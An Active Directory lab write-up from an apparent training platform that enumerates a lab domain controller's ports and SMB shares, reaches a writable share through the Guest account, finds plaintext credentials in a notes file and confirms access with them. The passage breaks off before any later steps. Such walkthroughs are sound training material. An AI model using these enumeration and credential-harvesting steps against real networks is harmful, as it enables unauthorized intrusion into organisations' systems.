
---
title: "Martini AD"
summary: "AD LAB."
date: 2026-12-03
platform: "Hack smarter"
difficulty: "Easy"
tags: ["Active Directory"]
draft: false
---

# NMAP SCAN 

```
rustscan -a 10.0.19.17 -- -A
```

```
PORT      STATE SERVICE       REASON          VERSION
53/tcp    open  domain        syn-ack ttl 126 Simple DNS Plus
88/tcp    open  kerberos-sec  syn-ack ttl 126 Microsoft Windows Kerberos (server time: 2026-12-02 11:23:58Z)
135/tcp   open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
139/tcp   open  netbios-ssn   syn-ack ttl 126 Microsoft Windows netbios-ssn
389/tcp   open  ldap          syn-ack ttl 126 Microsoft Windows Active Directory LDAP (Domain: DRY.MARTINI.BARS, Site: Default-First-Site-Name)
445/tcp   open  microsoft-ds? syn-ack ttl 126
464/tcp   open  kpasswd5?     syn-ack ttl 126
593/tcp   open  ncacn_http    syn-ack ttl 126 Microsoft Windows RPC over HTTP 1.0
636/tcp   open  tcpwrapped    syn-ack ttl 126
3268/tcp  open  ldap          syn-ack ttl 126 Microsoft Windows Active Directory LDAP (Domain: DRY.MARTINI.BARS, Site: Default-First-Site-Name)
3269/tcp  open  tcpwrapped    syn-ack ttl 126
3389/tcp  open  ms-wbt-server syn-ack ttl 126
| ssl-cert: Subject: commonName=DC01.DRY.MARTINI.BARS
| Issuer: commonName=DC01.DRY.MARTINI.BARS
| Public Key type: rsa
| Public Key bits: 2048
| Signature Algorithm: sha256WithRSAEncryption
| Not valid before: 2026-12-01T11:15:53
| Not valid after:  2027-06-02T11:15:53
| MD5:     bd8b b96f d405 a29b 6454 a01c 0352 4417
| SHA-1:   2a23 55dc fc7d 02e4 43a9 341c 14c9 c3c2 f933 cf45
| SHA-256: 67a8 fba3 a1ee 7319 bfbd b653 558c af28 c016 c035 4bc4 d9cd 43a5 e667 a03d 45a6
| -----BEGIN CERTIFICATE-----
| MIIC7jCCAdagAwIBAgIQHlzFrf4PJL5KMAJnZXsp9DANBgkqhkiG9w0BAQsFADAg
| MR4wHAYDVQQDExVEQzAxLkRSWS5NQVJUSU5JLkJBUlMwHhcNMjYxMjAxMTExNTUz
| WhcNMjcwNjAyMTExNTUzWjAgMR4wHAYDVQQDExVEQzAxLkRSWS5NQVJUSU5JLkJB
| UlMwggEiMA0GCSqGSIb3DQEBAQUAA4IBDwAwggEKAoIBAQCtAjPIQZU9/J5dgd45
| 1TA2VE4nvKbaKOO56T+IK1v5Q4fAOeIcwX0mmDCXP4IU72aLlE1gXf35nAZEtfuc
| oFDhjrIsUWPwddoFc4cciN+SbwFV9JFqJJBUFLIO6e8HGLfXmhd7bVz1rPs/NPBb
| m76gKseAavC6ORIApv3MNzm1V/COs6JdLcrjtue88Irfh47OnxvRvr/T/ccjy4lx
| uBpZOHoAuGMEmTWT9QnzfTPs90mpuv4NJqTWdZYVp0svA0QQMF+5IdP08hIId2VC
| T0K1fq/vtLdezONSHmm/MB0Sk46G5h0SzcKLrRpu4GQnTlZ2cc5f7AYKf5+p7sfG
| 5Z3hAgMBAAGjJDAiMBMGA1UdJQQMMAoGCCsGAQUFBwMBMAsGA1UdDwQEAwIEMDAN
| BgkqhkiG9w0BAQsFAAOCAQEAQ31wUiX025IMhRQh2oCk8vGc55oGA5srycBvKKBy
| +8tcWoxMm+b8bruasGim/DjM1QL0bjv++ejgzkgExltfWPUcVouf8Xe1hdA52G8A
| i5SJACCgfduhvmYePOFv8LNIVAxq5QOJ0NT8BC/+RcBhii+HkML5mCWQCSatwsF0
| ePjys2mZBwX9cNB+u1U7SkKHjMs4l0sIiqQn0Cz3WY9U38GH7rSQg3pYKl3x9sRH
| n41RxZs/5mkuTuA50VUVYuGlNG9Phfq75PJLb+xBSvyoNedwOSUMhl4Sb0j4Uv7Z
| ixfuSJyruEDGQNmEmWaecjQl6R1loIerrvuwNUc1j32wNw==
|_-----END CERTIFICATE-----

```



# SMB ENUMARATIONS

```
┌──(Unknown㉿User)-[~/martin_AD]
└─$ nxc smb 10.0.19.17 -u '' -p '' --shares                      
SMB         10.0.19.17      445    DC01             [*] Windows 11 / Server 2025 Build 26100 x64 (name:DC01) (domain:DRY.MARTINI.BARS) (signing:True) (SMBv1:None)
SMB         10.0.19.17      445    DC01             [+] DRY.MARTINI.BARS\: 
SMB         10.0.19.17      445    DC01             [*] Enumerated shares
SMB         10.0.19.17      445    DC01             Share           Permissions     Remark
SMB         10.0.19.17      445    DC01             -----           -----------     ------
SMB         10.0.19.17      445    DC01             ADMIN$                          Remote Admin
SMB         10.0.19.17      445    DC01             C$                              Default share
SMB         10.0.19.17      445    DC01             IPC$                            Remote IPC
SMB         10.0.19.17      445    DC01             NETLOGON                        Logon server share 
SMB         10.0.19.17      445    DC01             notes                           
SMB         10.0.19.17      445    DC01             SYSVOL                          Logon server share 

```

- We can List the shares the Anonymously but we don't have any permissions to Read and Write for the shares


# Checking for the GUEST Account 

SO as a security Practices in an Environment the Guest account have to b disable so we have to check when doing an AD LAB that the Guest account is disable !

```
┌──(Unknown㉿User)-[~/martin_AD]
└─$ nxc smb 10.0.19.17 -u 'Guest' -p '' --shares


SMB         10.0.19.17      445    DC01             [*] Windows 11 / Server 2025 Build 26100 x64 (name:DC01) (domain:DRY.MARTINI.BARS) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.0.19.17      445    DC01             [+] DRY.MARTINI.BARS\Guest: 
SMB         10.0.19.17      445    DC01             [*] Enumerated shares
SMB         10.0.19.17      445    DC01             Share           Permissions     Remark
SMB         10.0.19.17      445    DC01             -----           -----------     ------
SMB         10.0.19.17      445    DC01             ADMIN$                          Remote Admin
SMB         10.0.19.17      445    DC01             C$                              Default share
SMB         10.0.19.17      445    DC01             IPC$            READ            Remote IPC
SMB         10.0.19.17      445    DC01             NETLOGON                        Logon server share 
SMB         10.0.19.17      445    DC01             notes           READ,WRITE      
SMB         10.0.19.17      445    DC01             SYSVOL                          Logon server share 

```

- AS we can see that when we have Tried to List the Shares as Guest we Read access to IPC$ and the Share notes have READ,WRITE Access so that ! 


- Now we have Discover that we can read the notes so we have used the Smb-client to connect to share so we can Access the share

```
┌──(Unknown㉿User)-[~/martin_AD]
└─$ smbclient \\\\DC01.DRY.MARTINI.BARS\\notes -U 'Guest'                                            
Password for [WORKGROUP\Guest]:
Try "help" to get a list of possible commands.
smb: \> ls
  .                                   D        0  Wed Dec  2 06:49:50 2026
  ..                                DHS        0  Sat Jan 17 11:38:33 2026
  notes.txt                           A      129  Sat Jan 17 11:38:47 2026

                7731967 blocks of size 4096. 1605666 blocks available

```

As you can see that we have used the Common name of Computer  and then the share name  and tried to login as a Guest to  connect so we find a file notes.txt soi we have used Get command to Download the file to our Local machine !


After Downloading the file we have used the cat command to get the content of the file and we have found some creds :

```
cat notes.txt 
- Order more gin for lakeside
- Look for an engagement ring
- Check that notes works from Linux Mint

creds
mprice:*martini*  
```

Now that we have found the creds we can use this creds to get Initial access to the domain :!

# Initial Access


```
┌──(Unknown㉿User)-[~/martin_AD]
└─$ nxc smb 10.0.19.17 -u mprice -p '*martini*' --shares 
      
SMB         10.0.19.17      445    DC01             [*] Windows 11 / Server 2025 Build 26100 x64 (name:DC01) (domain:DRY.MARTINI.BARS) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.0.19.17      445    DC01             [+] DRY.MARTINI.BARS\mprice:*martini* 
SMB         10.0.19.17      445    DC01             [*] Enumerated shares
SMB         10.0.19.17      445    DC01             Share           Permissions     Remark
SMB         10.0.19.17      445    DC01             -----           -----------     ------
SMB         10.0.19.17      445    DC01             ADMIN$                          Remote Admin
SMB         10.0.19.17      445    DC01             C$                              Default share
SMB         10.0.19.17      445    DC01             IPC$            READ            Remote IPC
SMB         10.0.19.17      445    DC01             NETLOGON        READ            Logon server share 
SMB         10.0.19.17      445    DC01             notes           READ,WRITE      
SMB         10.0.19.17      445    DC01             SYSVOL          READ            Logon server share 

```


So that we have done the Initial access process so here we can see many information about the shares so now we can use the Blood hound to collect some loot so the commands have been used is bloody ad tool to get the loot so the command is below

